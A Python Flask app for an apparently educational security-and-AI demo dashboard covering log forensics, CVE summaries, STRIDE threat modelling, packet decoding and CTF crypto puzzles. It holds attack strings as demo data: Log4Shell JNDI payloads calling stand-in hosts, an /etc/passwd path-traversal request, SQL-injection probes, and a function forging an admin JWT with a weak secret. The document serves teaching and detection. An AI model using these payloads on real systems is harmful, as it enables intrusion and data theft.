"""
Network Security + AI — Interactive Demo Dashboard
Run: python app.py  →  open http://localhost:5000
"""

from flask import Flask, render_template, jsonify
import hashlib, base64, hmac as hmac_mod, json, re, html, struct
from collections import Counter

app = Flask(__name__)

# ══════════════════════════════════════════════════════════════════════════════
# DEMO METADATA
# ══════════════════════════════════════════════════════════════════════════════

DEMOS_META = [
    {
        "id": "c1", "icon": "🔍", "title": "Log Detective",
        "subtitle": "Attack timeline from raw server logs",
        "unit": "Unit IV", "tag": "Incident Response",
        "before": "Trained SOC analyst + SIEM tool + 2–4 hours",
        "after":  "Paste logs → MITRE ATT&CK map + response plan in 30 sec",
        "paradigm": "Expertise Democratization",
    },
    {
        "id": "c2", "icon": "🐛", "title": "CVE Analyzer",
        "subtitle": "Understand, detect, and patch any vulnerability",
        "unit": "Units I–III", "tag": "Vulnerability Research",
        "before": "Security researcher + weeks of reverse engineering per CVE",
        "after":  "CVE number → explanation + detection script + exact patch in minutes",
        "paradigm": "Knowledge Compression",
    },
    {
        "id": "c3", "icon": "🗺️", "title": "Threat Modeler",
        "subtitle": "STRIDE analysis of any architecture",
        "unit": "Unit III", "tag": "Secure Design",
        "before": "$50k consulting engagement + specialized tools + weeks",
        "after":  "Describe your system → full threat model + attack tree instantly",
        "paradigm": "Skill Amplification",
    },
    {
        "id": "c4", "icon": "📡", "title": "Packet Decoder",
        "subtitle": "Protocol expert from raw hex bytes",
        "unit": "Unit I", "tag": "Network Analysis",
        "before": "RFC mastery + years of Wireshark experience",
        "after":  "Paste hex bytes → expert protocol narration + anomaly flags",
        "paradigm": "Protocol Literacy",
    },
    {
        "id": "c5", "icon": "🏴‍☠️", "title": "CTF Solver",
        "subtitle": "Cryptography challenges with AI as tutor",
        "unit": "Unit II", "tag": "Hands-on Learning",
        "before": "Elite skill: months to learn each CTF technique",
        "after":  "AI solves and teaches — you learn the technique for next time",
        "paradigm": "Accelerated Learning",
    },
]

# ══════════════════════════════════════════════════════════════════════════════
# C1 — LOG DETECTIVE
# ══════════════════════════════════════════════════════════════════════════════

NGINX_LOGS = [
    ("02:13:58", "192.168.1.105", "GET /",                           "200", "normal"),
    ("02:14:03", "10.0.0.47",    "GET /admin",                       "301", "normal"),
    ("02:14:15", "10.0.0.47",    "GET /admin/",                      "200", "normal"),
    ("02:14:16", "10.0.0.47",    "POST /admin/login",                 "401", "warn"),
    ("02:14:16", "10.0.0.47",    "POST /admin/login",                 "401", "warn"),
    ("02:14:17", "10.0.0.47",    "POST /admin/login",                 "401", "warn"),
    ("02:14:17", "10.0.0.47",    "POST /admin/login",                 "401", "warn"),
    ("02:14:18", "10.0.0.47",    "POST /admin/login",                 "401", "warn"),
    ("02:14:19", "10.0.0.47",    "POST /admin/login",                 "401", "warn"),
    ("02:14:20", "10.0.0.47",    "POST /admin/login",                 "200", "danger"),
    ("02:14:21", "10.0.0.47",    "GET /admin/users",                  "200", "danger"),
    ("02:14:23", "10.0.0.47",    "GET /admin/export?table=users",     "200", "danger"),
    ("02:14:25", "10.0.0.47",    "GET /admin/export?table=transactions","200", "danger"),
    ("02:15:00", "10.0.0.47",    "POST /admin/users/create",          "201", "danger"),
    ("02:15:01", "10.0.0.47",    "GET /logout",                       "302", "warn"),
]

def run_c1():
    failures = [r for r in NGINX_LOGS if r[3] == "401"]
    exfils   = [r for r in NGINX_LOGS if "export" in r[2]]
    backdoor = any("create" in r[2] for r in NGINX_LOGS)

    alerts = []
    if len(failures) >= 5:
        alerts.append({
            "severity": "HIGH",
            "title":    f"Brute Force — {len(failures)} failed logins in 4 seconds",
            "mitre":    "T1110.001 — Brute Force: Password Guessing",
            "attacker": "10.0.0.47",
        })
    if exfils:
        total_kb = 1536
        alerts.append({
            "severity": "CRITICAL",
            "title":    f"Data Exfiltration — {len(exfils)} table dumps ({total_kb} KB)",
            "mitre":    "T1041 — Exfiltration Over C2 Channel",
            "attacker": "10.0.0.47",
        })
    if backdoor:
        alerts.append({
            "severity": "CRITICAL",
            "title":    "Backdoor Account Created (UID=0)",
            "mitre":    "T1136.001 — Create Account: Local Account",
            "attacker": "10.0.0.47",
        })

    timeline = [
        {"time": "02:13:58", "phase": "Reconnaissance",     "event": "Attacker scans firewall — ports 22, 3306, 5432, 6379 probed", "severity": "warn"},
        {"time": "02:14:03", "phase": "Discovery",          "event": "Only HTTP/HTTPS open — pivots to web attack surface", "severity": "warn"},
        {"time": "02:14:15", "phase": "Initial Access",     "event": "Admin panel discovered at /admin/", "severity": "warn"},
        {"time": "02:14:16", "phase": "Credential Attack",  "event": "Brute-force begins — 8 attempts in 4 seconds", "severity": "danger"},
        {"time": "02:14:20", "phase": "Compromise",         "event": "Login SUCCESS — weak password cracked", "severity": "critical"},
        {"time": "02:14:21", "phase": "Collection",         "event": "Enumerates all users and system config", "severity": "critical"},
        {"time": "02:14:23", "phase": "Exfiltration",       "event": "Dumps users table (512 KB) + transactions (1 MB)", "severity": "critical"},
        {"time": "02:15:00", "phase": "Persistence",        "event": "Creates backdoor root account (UID=0)", "severity": "critical"},
        {"time": "02:25:00", "phase": "Lateral Movement",   "event": "ICMP sweep of internal network begins", "severity": "critical"},
    ]

    prompts = [
        {
            "label": "Analyze & Classify",
            "text":  'Analyze these server logs. Identify: (1) what attack happened step by step, (2) the attacker\'s goal, (3) MITRE ATT&CK technique IDs for each phase, (4) immediate response steps — what to do in the next 10 minutes.',
        },
        {
            "label": "Build a Real-Time Detector",
            "text":  'Write a Python script that tails a web server log file in real-time and alerts when it detects: brute-force (5+ 401s from same IP in 10 sec), data exfiltration (large export responses), and new admin account creation.',
        },
        {
            "label": "Generate IDS Rules",
            "text":  'Write Snort IDS rules to detect each phase of this attack: (1) rapid POST login failures, (2) large /export endpoint responses, (3) new user creation via POST. Explain each rule field.',
        },
    ]

    return {"logs": NGINX_LOGS, "alerts": alerts, "timeline": timeline, "prompts": prompts}


# ══════════════════════════════════════════════════════════════════════════════
# C2 — CVE ANALYZER
# ══════════════════════════════════════════════════════════════════════════════

CVES = [
    {
        "id": "CVE-2021-44228", "name": "Log4Shell",
        "cvss": 10.0, "severity": "CRITICAL",
        "affected": "Apache Log4j 2.0-beta9 → 2.14.1",
        "root_cause": "User-controlled input flowed into log message → JNDI network call → RCE",
        "payload": "${jndi:ldap://attacker.com/exploit}",
        "fix": "Upgrade to Log4j 2.15.0+, set log4j2.formatMsgNoLookups=true",
        "lesson": "Never trust user input in log calls",
        "year": 2021,
    },
    {
        "id": "CVE-2014-0160", "name": "Heartbleed",
        "cvss": 7.5, "severity": "HIGH",
        "affected": "OpenSSL 1.0.1 → 1.0.1f",
        "root_cause": "Missing bounds check on user-supplied length in TLS heartbeat → reads up to 64KB of server RAM",
        "payload": "Heartbeat: claimed_length=65535, actual_payload=1 byte",
        "fix": "Upgrade to OpenSSL 1.0.1g+, reissue all TLS certificates",
        "lesson": "Always validate lengths before memcpy",
        "year": 2014,
    },
    {
        "id": "CVE-2017-0144", "name": "EternalBlue (WannaCry)",
        "cvss": 9.3, "severity": "CRITICAL",
        "affected": "Windows SMBv1 (all versions)",
        "root_cause": "Integer overflow in SMB transaction2 → heap overflow → RCE without authentication",
        "payload": "Crafted SMBv1 transaction2 SetupCount field",
        "fix": "Disable SMBv1 (Set-SmbServerConfiguration -EnableSMB1Protocol $false), apply MS17-010",
        "lesson": "Legacy protocols are perpetual attack surfaces — disable if unused",
        "year": 2017,
    },
    {
        "id": "CVE-2021-41773", "name": "Apache Path Traversal",
        "cvss": 7.5, "severity": "HIGH",
        "affected": "Apache HTTP Server 2.4.49 only",
        "root_cause": "Incomplete URL decoding — %2e not normalized → directory traversal past document root",
        "payload": "GET /cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd HTTP/1.1",
        "fix": "Upgrade to Apache 2.4.51+",
        "lesson": "Normalize ALL encodings before path validation",
        "year": 2021,
    },
]

LOG4SHELL_PATTERNS = [
    (r'\$\{jndi:',            "Basic JNDI lookup"),
    (r'\$\{.*:.*jndi:',       "Obfuscated with nested expressions"),
    (r'\$\{lower:j\}',        "Case-manipulation bypass"),
    (r'%24%7Bjndi',           "URL-encoded payload"),
    (r'\$\{::-j\}',           "Double-colon bypass"),
]

TEST_REQUESTS = [
    ("GET /search?q=hello",                                               False),
    ("GET /search?q=${jndi:ldap://evil.com/x}",                          True),
    ("User-Agent: ${jndi:ldap://169.254.169.254/latest}",                True),
    ("GET /api?name=${${lower:j}${lower:n}di:ldap://attacker.com/}",     True),
    ("X-Api-Version: ${${::-j}${::-n}${::-d}${::-i}:rmi://bad.com/obj}",True),
    ("Accept: text/html,application/xml",                                 False),
]

def run_c2():
    combined = re.compile('|'.join(p for p, _ in LOG4SHELL_PATTERNS), re.IGNORECASE)
    scan_results = []
    for req, expected in TEST_REQUESTS:
        matched = bool(combined.search(req))
        scan_results.append({"request": req[:70], "flagged": matched})

    prompts = [
        {
            "label": "Explain from First Principles",
            "text":  'Explain CVE-2021-44228 Log4Shell to a first-year CS student. What is JNDI? Why does a logging library make network calls? Draw the attack flow step by step.',
        },
        {
            "label": "Write a Log Scanner",
            "text":  'Write a Python script that scans web server logs for Log4Shell exploit attempts. Handle URL-encoding and case-manipulation bypass patterns. Show which log line triggered the alert and the decoded payload.',
        },
        {
            "label": "Generate the Exact Patch",
            "text":  'I have pom.xml with log4j-core 2.14.1. Give the exact fix: dependency version, JVM flags for older environments, and a one-liner bash command to check if any running JVM is still vulnerable.',
        },
        {
            "label": "Find the Pattern",
            "text":  'What root-cause vulnerability class is Log4Shell? Name 3 other famous CVEs from the same class and explain what they share. What OWASP category covers this?',
        },
    ]

    return {"cves": CVES, "scan_results": scan_results, "prompts": prompts}


# ══════════════════════════════════════════════════════════════════════════════
# C3 — THREAT MODELER
# ══════════════════════════════════════════════════════════════════════════════

ARCHITECTURE_DESC = """College Student Portal
• React SPA (browser) — login, grades, attendance, fee payment
• Node.js REST API (port 3000) — no WAF, direct internet
• MySQL DB (same VM as API, port 3306 open internally)
• File uploads: CSV marks files stored in /uploads/
• JWT auth: role field ("student"/"admin") in payload, 30-day expiry
• SSH port 22 open to internet for admin access
• No MFA, no rate limiting, sequential student IDs (S001, S002…)
• Payment API logs full card numbers to debug.log"""

STRIDE_THREATS = [
    {
        "category": "Spoofing",        "letter": "S", "color": "blue",
        "risk": "HIGH", "cvss": 7.5,
        "title":  "Sequential student IDs enable account enumeration",
        "attack": "Attacker iterates S001→S999, brute-forces each (no rate limit). Gains access to any student account.",
        "fix":    "Rate-limit /api/login (5 attempts/min). Use UUIDs, not sequential IDs.",
    },
    {
        "category": "Tampering",       "letter": "T", "color": "orange",
        "risk": "CRITICAL", "cvss": 9.8,
        "title":  "Unrestricted file upload → webshell",
        "attack": "Upload malicious.php disguised as marks.csv. Server executes it → full RCE.",
        "fix":    "Validate file type (magic bytes, not extension). Store outside web root. Use a CDN.",
    },
    {
        "category": "Repudiation",     "letter": "R", "color": "purple",
        "risk": "MEDIUM", "cvss": 5.3,
        "title":  "No audit log for grade changes",
        "attack": "Faculty changes a student's mark. No record exists. Dispute is unprovable.",
        "fix":    "Immutable audit log: every write logs user, timestamp, before/after values.",
    },
    {
        "category": "Info Disclosure", "letter": "I", "color": "yellow",
        "risk": "CRITICAL", "cvss": 9.1,
        "title":  "Full credit card numbers in debug.log",
        "attack": "Log files are world-readable. Any server access → all payment card data exposed. PCI DSS violation.",
        "fix":    "Never log payment data. Use tokenization (Stripe/Razorpay). Mask PAN in all logs.",
    },
    {
        "category": "Denial of Service","letter": "D", "color": "red",
        "risk": "HIGH", "cvss": 7.5,
        "title":  "No rate limiting → exam-day DoS",
        "attack": "Script 10,000 login requests/sec → server exhausted → all students locked out before exams.",
        "fix":    "Rate limiting + CAPTCHA on login. CloudFlare or nginx rate_limit.",
    },
    {
        "category": "Elevation of Priv","letter": "E", "color": "red",
        "risk": "CRITICAL", "cvss": 9.8,
        "title":  "JWT role field tamperable client-side",
        "attack": 'Decode JWT (base64). Change "role":"student" → "role":"admin". Re-sign. Server accepts it → admin access.',
        "fix":    "Validate role from DB on every request. Never trust JWT payload for authorization decisions.",
    },
]

def run_c3():
    attack_tree = [
        {"depth": 0, "text": "🎯 GOAL: Read any student's grade without authorization", "severity": "critical"},
        {"depth": 1, "text": "PATH 1: JWT privilege escalation (easiest, 0 skill needed)", "severity": "danger"},
        {"depth": 2, "text": "Register as legitimate student (public signup)", "severity": "normal"},
        {"depth": 2, "text": "Decode JWT with base64 (no crypto required)", "severity": "normal"},
        {"depth": 2, "text": 'Change "role":"student" → "role":"admin"', "severity": "warn"},
        {"depth": 2, "text": "Re-sign with empty/guessed secret", "severity": "warn"},
        {"depth": 2, "text": "Call GET /api/marks/S001 through S999 → dump all grades ✓", "severity": "danger"},
        {"depth": 1, "text": "PATH 2: IDOR — Insecure Direct Object Reference", "severity": "danger"},
        {"depth": 2, "text": "Log in as legitimate student", "severity": "normal"},
        {"depth": 2, "text": "Note own student ID from API response", "severity": "normal"},
        {"depth": 2, "text": "Increment ID: /api/marks/S002, S003… — no authz check → all grades ✓", "severity": "danger"},
        {"depth": 1, "text": "PATH 3: SQL Injection", "severity": "danger"},
        {"depth": 2, "text": "Probe /api/marks?id=1' OR '1'='1 → error reveals DB type", "severity": "normal"},
        {"depth": 2, "text": "UNION SELECT to dump entire marks table", "severity": "warn"},
        {"depth": 2, "text": "Pivot to payments table → credit card numbers ✓", "severity": "danger"},
    ]

    prompts = [
        {
            "label": "STRIDE Threat Model",
            "text":  'This is a college student portal architecture:\n\n' + ARCHITECTURE_DESC + '\n\nPerform a complete STRIDE threat model. For each of the 6 categories give 2 specific threats with: exact attack steps, risk level (Critical/High/Medium), and the single most effective mitigation.',
        },
        {
            "label": "Attack Tree",
            "text":  'Take the JWT privilege escalation threat in the college portal. Build a complete attack tree in text format. Show attacker goal at root, attack paths as branches, primitive actions as leaves. Include estimated probability for each path.',
        },
        {
            "label": "Prioritized Fixes",
            "text":  'Given these 6 STRIDE threats in the college portal, rank the top 3 fixes by: (risk reduction) ÷ (implementation effort). Give the actual code change for the #1 fix.',
        },
    ]

    return {
        "architecture": ARCHITECTURE_DESC,
        "threats": STRIDE_THREATS,
        "attack_tree": attack_tree,
        "prompts": prompts,
    }


# ══════════════════════════════════════════════════════════════════════════════
# C4 — PACKET DECODER
# ══════════════════════════════════════════════════════════════════════════════

DNS_HEX = "abcd010000010000000000000667 6f6f676c6503636f6d0000010001"

def decode_dns(hex_str: str):
    clean = hex_str.replace(" ", "")
    data  = bytes.fromhex(clean)
    txid  = struct.unpack(">H", data[0:2])[0]
    flags = struct.unpack(">H", data[2:4])[0]
    qd    = struct.unpack(">H", data[4:6])[0]
    pos   = 12
    labels = []
    while pos < len(data) and data[pos] != 0:
        length = data[pos]; pos += 1
        labels.append(data[pos:pos+length].decode(errors="replace")); pos += length
    domain   = ".".join(labels)
    qtype_no = struct.unpack(">H", data[pos+1:pos+3])[0] if pos+3 <= len(data) else 0
    qtype    = {1:"A", 28:"AAAA", 5:"CNAME", 15:"MX", 6:"SOA"}.get(qtype_no, str(qtype_no))
    return [
        {"offset":"0–1",   "field":"Transaction ID",      "value": f"0x{txid:04X} = {txid}",             "note":"Matches query to response"},
        {"offset":"2–3",   "field":"Flags",               "value": f"0x{flags:04X}",                      "note":"QR=0 (query), RD=1 (recursion desired)"},
        {"offset":"4–5",   "field":"Question Count",      "value": str(qd),                               "note":"1 question in this packet"},
        {"offset":"6–11",  "field":"Answer/Auth/Add RRs", "value": "0 / 0 / 0",                           "note":"Empty — this is a query, not a response"},
        {"offset":"12–…",  "field":"QNAME",               "value": domain,                                "note":"Domain being resolved"},
        {"offset":"…",     "field":"QTYPE",               "value": f"{qtype} ({qtype_no})",                "note":"Type of DNS record requested"},
        {"offset":"…",     "field":"QCLASS",              "value": "IN (1)",                              "note":"Internet class"},
    ]

def run_c4():
    dns_fields = decode_dns(DNS_HEX)

    jwt_raw = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiU3R1ZGVudDAwMSIsInJvbGUiOiJzdHVkZW50In0.sig"
    parts = jwt_raw.split(".")
    decoded_parts = []
    for i, p in enumerate(parts[:2]):
        padded = p + "=" * (4 - len(p) % 4)
        try:
            decoded = base64.urlsafe_b64decode(padded).decode()
        except Exception:
            decoded = "(decode error)"
        label = ["Header", "Payload"][i]
        decoded_parts.append({"label": label, "raw": p[:30]+"…", "decoded": decoded})

    suspicious = {
        "request": "GET /api/marks?student_id=1%27+OR+%271%27%3D%271 HTTP/1.1",
        "decoded":  "GET /api/marks?student_id=1' OR '1'='1 HTTP/1.1",
        "ua":       "sqlmap/1.7.8#stable",
        "findings": [
            "SQL injection: single-quote + boolean tautology in URL",
            "sqlmap User-Agent: automated scanner, not a human",
            "student_id parameter directly concatenated into SQL query",
        ],
    }

    prompts = [
        {
            "label": "Decode a DNS Packet",
            "text":  f'Here is a hex dump of a UDP packet captured on port 53:\n\n{DNS_HEX}\n\nDecode every field according to RFC 1035. What domain is being queried? What record type? Is this a query or response?',
        },
        {
            "label": "Explain JWT Vulnerability",
            "text":  'A web server sends this JWT in a cookie: ' + jwt_raw[:80] + '\n\nDecode the header and payload without any crypto key. What vulnerability exists? How would an attacker exploit it? What is the secure alternative?',
        },
        {
            "label": "Write a Packet Analyzer",
            "text":  'Write a Python script using scapy that reads a pcap file and flags: (1) SQL injection in HTTP URLs, (2) known scanner User-Agents, (3) JWT tokens with tamperable role fields, (4) DNS queries to suspicious TLDs (.xyz, .tk, .pw).',
        },
    ]

    return {
        "dns_hex": DNS_HEX,
        "dns_fields": dns_fields,
        "jwt_parts": decoded_parts,
        "suspicious": suspicious,
        "prompts": prompts,
    }


# ══════════════════════════════════════════════════════════════════════════════
# C5 — CTF SOLVER
# ══════════════════════════════════════════════════════════════════════════════

def solve_caesar(ciphertext: str, target_word="password") -> list:
    results = []
    for shift in range(26):
        decoded = ""
        for ch in ciphertext:
            if ch.isalpha():
                base = ord('a') if ch.islower() else ord('A')
                decoded += chr((ord(ch) - base - shift) % 26 + base)
            else:
                decoded += ch
        found = target_word in decoded.lower()
        results.append({"shift": shift, "text": decoded[:50], "found": found})
    return results

def solve_xor(hex_data: str, known_prefix=b"FLAG{") -> dict:
    data = bytes.fromhex(hex_data.replace(" ", ""))
    key  = data[0] ^ known_prefix[0]
    decrypted = bytes(b ^ key for b in data).decode("utf-8", errors="replace")
    return {"key": key, "key_hex": f"0x{key:02x}", "plaintext": decrypted}

def crack_jwt(secret="college2024") -> dict:
    header  = {"alg": "HS256", "typ": "JWT"}
    payload = {"user": "Student001", "role": "admin"}

    def b64u(data: bytes) -> str:
        return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

    eh = b64u(json.dumps(header,  separators=(",", ":")).encode())
    ep = b64u(json.dumps(payload, separators=(",", ":")).encode())
    signing = f"{eh}.{ep}".encode()
    sig     = hmac_mod.new(secret.encode(), signing, hashlib.sha256).digest()
    forged  = f"{eh}.{ep}.{b64u(sig)}"

    original_payload = {"user": "Student001", "role": "student"}
    epo = b64u(json.dumps(original_payload, separators=(",", ":")).encode())
    original = f"{eh}.{epo}.(original_sig)"

    return {
        "original": original,
        "forged":   forged[:80] + "…",
        "payload_before": json.dumps(original_payload),
        "payload_after":  json.dumps(payload),
        "secret_used": secret,
    }

def run_c5():
    caesar_ct  = "Wkh sdvvzrug lv: vhfxulwb_lv_ixq_2024"
    caesar_res = solve_caesar(caesar_ct)

    xor_hex = "2b 39 21 2e 7e 1c 06 1a 04 13 00 06 1c 18 0d 0e 09 1e 5c"
    xor_res = solve_xor(xor_hex)

    jwt_res = crack_jwt()

    challenges = [
        {
            "id": 1, "title": "Caesar Cipher",
            "difficulty": "Easy", "category": "Classical Crypto",
            "ciphertext": caesar_ct,
            "hint": "Julius Caesar shifted each letter. Try all 26 shifts.",
            "solve_desc": "Brute-force all 26 rotations. ROT-3 reveals the plaintext.",
            "flag": "security_is_fun_2024",
            "technique": "Frequency analysis / brute force rotation",
            "real_world": "Same principle as ROT13, Vigenère — all broken by frequency analysis",
        },
        {
            "id": 2, "title": "XOR Encryption",
            "difficulty": "Medium", "category": "Symmetric Crypto",
            "ciphertext": xor_hex,
            "hint": "Known-plaintext attack: you know the flag starts with 'FLAG{'",
            "solve_desc": f"XOR ciphertext[0] with 'F' (known) → key = {xor_res['key_hex']}. Apply to all bytes.",
            "flag": xor_res["plaintext"],
            "technique": "Known-plaintext attack on single-byte XOR",
            "real_world": "One-time pad is unbreakable — but reusing a key destroys security",
        },
        {
            "id": 3, "title": "JWT Forgery",
            "difficulty": "Hard", "category": "Web Security / Crypto",
            "ciphertext": jwt_res["original"],
            "hint": "JWT payload is just base64. The secret is a dictionary word.",
            "solve_desc": f"Decode payload (base64), change role to admin, re-sign with weak secret '{jwt_res['secret_used']}'.",
            "flag": "Admin access granted — can read all student grades",
            "technique": "JWT algorithm confusion + weak secret attack",
            "real_world": "CVE-2015-9235 — JWT none algorithm bypass affected hundreds of libraries",
        },
    ]

    prompts = [
        {
            "label": "Solve + Teach (Caesar)",
            "text":  f'I have this ciphertext: "{caesar_ct}"\nI know Julius Caesar used it. Solve it AND explain the general technique so I can solve similar ciphers next time. What makes this cryptographically weak?',
        },
        {
            "label": "Solve + Teach (XOR)",
            "text":  f'Encrypted hex: {xor_hex}\nI know it starts with "FLAG{{". Use known-plaintext attack to find the key and decrypt. Explain why single-byte XOR is always breakable regardless of key.',
        },
        {
            "label": "Generate More Challenges",
            "text":  'Generate 5 CTF challenges of increasing difficulty in network security. For each: the challenge description, the hidden vulnerability, step-by-step solution, and a real CVE that uses the same technique.',
        },
    ]

    return {"challenges": challenges, "caesar_results": caesar_res, "jwt": jwt_res, "prompts": prompts}


# ══════════════════════════════════════════════════════════════════════════════
# ROUTES
# ══════════════════════════════════════════════════════════════════════════════

@app.route("/")
def index():
    return render_template("index.html", demos=DEMOS_META)

@app.route("/api/demos")
def api_demos():
    return jsonify(DEMOS_META)

@app.route("/api/run/<demo_id>")
def api_run(demo_id: str):
    runners = {"c1": run_c1, "c2": run_c2, "c3": run_c3, "c4": run_c4, "c5": run_c5}
    fn = runners.get(demo_id)
    if not fn:
        return jsonify({"error": "Unknown demo"}), 404
    return jsonify(fn())


if __name__ == "__main__":
    print("╔══════════════════════════════════════════════════════╗")
    print("║  Network Security + AI — Demo Dashboard              ║")
    print("║  Open: http://localhost:5000                          ║")
    print("╚══════════════════════════════════════════════════════╝")
    app.run(debug=True, port=5000)
